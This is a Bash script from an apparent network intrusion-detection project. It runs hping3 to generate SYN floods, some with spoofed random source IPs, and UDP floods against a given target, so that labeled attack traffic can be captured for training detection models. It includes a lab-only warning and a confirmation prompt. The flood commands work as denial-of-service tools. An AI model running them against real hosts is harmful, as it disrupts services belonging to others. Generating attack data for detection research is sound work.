#!/usr/bin/env bash
#
# attack_generation/hping3_floods.sh
#
# Generates SYN-flood and UDP-flood attack traffic profiles against a
# target IP, used to produce the labeled attack samples in data/live/
# (e.g. attack_syn_real_v3.csv, attack_syn_rand_v3.csv, attack_udp_v3.csv,
# outbound_attack_v3.csv, outbound_attack_udp_v3.csv).
#
# Each profile corresponds 1:1 to one of the attack source files
# referenced in experiments/06_train_live_raw_binary_models.py and
# experiments/10_train_outbound_v4_raw_and_dedup_models.py:
#
#   syn_real  -> SYN flood using the attacking host's real source IP
#   syn_rand  -> SYN flood with randomized (spoofed) source IPs
#                (drives up unique_src_ips_1s / unique_dst_ips_1s)
#   udp       -> UDP flood (drives up packet_rate_1s with syn_ratio_1s = 0)
#
# IMPORTANT — Lab use only
# -------------------------
# These profiles generate real flood traffic. Only ever run this against
# a target you own or are explicitly authorized to test (e.g. a
# dedicated lab VM / IoT device on an isolated test network). Running
# this against third-party infrastructure is illegal in most
# jurisdictions and is not the intended use of this script.
#
# Requires: hping3, root privileges (raw sockets).
#
# Usage
# -----
#   sudo ./attack_generation/hping3_floods.sh syn_real  <target_ip> [duration_sec] [rate_pps]
#   sudo ./attack_generation/hping3_floods.sh syn_rand  <target_ip> [duration_sec] [rate_pps]
#   sudo ./attack_generation/hping3_floods.sh udp       <target_ip> [duration_sec] [rate_pps]
#
# Defaults: duration_sec=60, rate_pps=1000 (packets per second target,
# approximated via hping3's --faster / -i flags).

set -euo pipefail

DEFAULT_DURATION=60
DEFAULT_RATE_PPS=1000
DEST_PORT=80

require_root() {
    if [[ "${EUID}" -ne 0 ]]; then
        echo "[ERROR] This script must be run as root (raw sockets required)." >&2
        exit 1
    fi
}

require_hping3() {
    if ! command -v hping3 >/dev/null 2>&1; then
        echo "[ERROR] hping3 not found. Install it first (e.g. apt install hping3)." >&2
        exit 1
    fi
}

confirm_lab_target() {
    local target="$1"
    echo "[WARNING] About to generate flood traffic against: ${target}"
    echo "          This must be a host you own or are authorized to test."
    read -r -p "          Type 'yes' to continue: " confirmation
    if [[ "${confirmation}" != "yes" ]]; then
        echo "Aborted."
        exit 1
    fi
}

run_syn_real() {
    local target="$1" duration="$2" rate="$3"
    echo "[*] SYN flood (real source IP) -> ${target}:${DEST_PORT} for ${duration}s @ ~${rate}pps"
    timeout "${duration}" hping3 -S -p "${DEST_PORT}" --faster "${target}" || true
}

run_syn_rand() {
    local target="$1" duration="$2" rate="$3"
    echo "[*] SYN flood (randomized/spoofed source IPs) -> ${target}:${DEST_PORT} for ${duration}s @ ~${rate}pps"
    echo "    (--rand-source drives up unique_src_ips_1s / unique_dst_ips_1s in the captured traffic)"
    timeout "${duration}" hping3 -S -p "${DEST_PORT}" --rand-source --faster "${target}" || true
}

run_udp() {
    local target="$1" duration="$2" rate="$3"
    echo "[*] UDP flood -> ${target}:${DEST_PORT} for ${duration}s @ ~${rate}pps"
    timeout "${duration}" hping3 --udp -p "${DEST_PORT}" --faster "${target}" || true
}

main() {
    require_hping3

    local profile="${1:-}"
    local target="${2:-}"
    local duration="${3:-${DEFAULT_DURATION}}"
    local rate="${4:-${DEFAULT_RATE_PPS}}"

    if [[ -z "${profile}" || -z "${target}" ]]; then
        echo "Usage: $0 {syn_real|syn_rand|udp} <target_ip> [duration_sec] [rate_pps]" >&2
        exit 1
    fi

    require_root
    confirm_lab_target "${target}"

    case "${profile}" in
        syn_real)
            run_syn_real "${target}" "${duration}" "${rate}"
            ;;
        syn_rand)
            run_syn_rand "${target}" "${duration}" "${rate}"
            ;;
        udp)
            run_udp "${target}" "${duration}" "${rate}"
            ;;
        *)
            echo "Usage: $0 {syn_real|syn_rand|udp} <target_ip> [duration_sec] [rate_pps]" >&2
            exit 1
            ;;
    esac

    echo "[OK] Attack profile '${profile}' finished."
    echo "     Capture traffic concurrently with src/features/extractor.py to"
    echo "     produce labeled feature rows for data/live/."
}

main "$@"
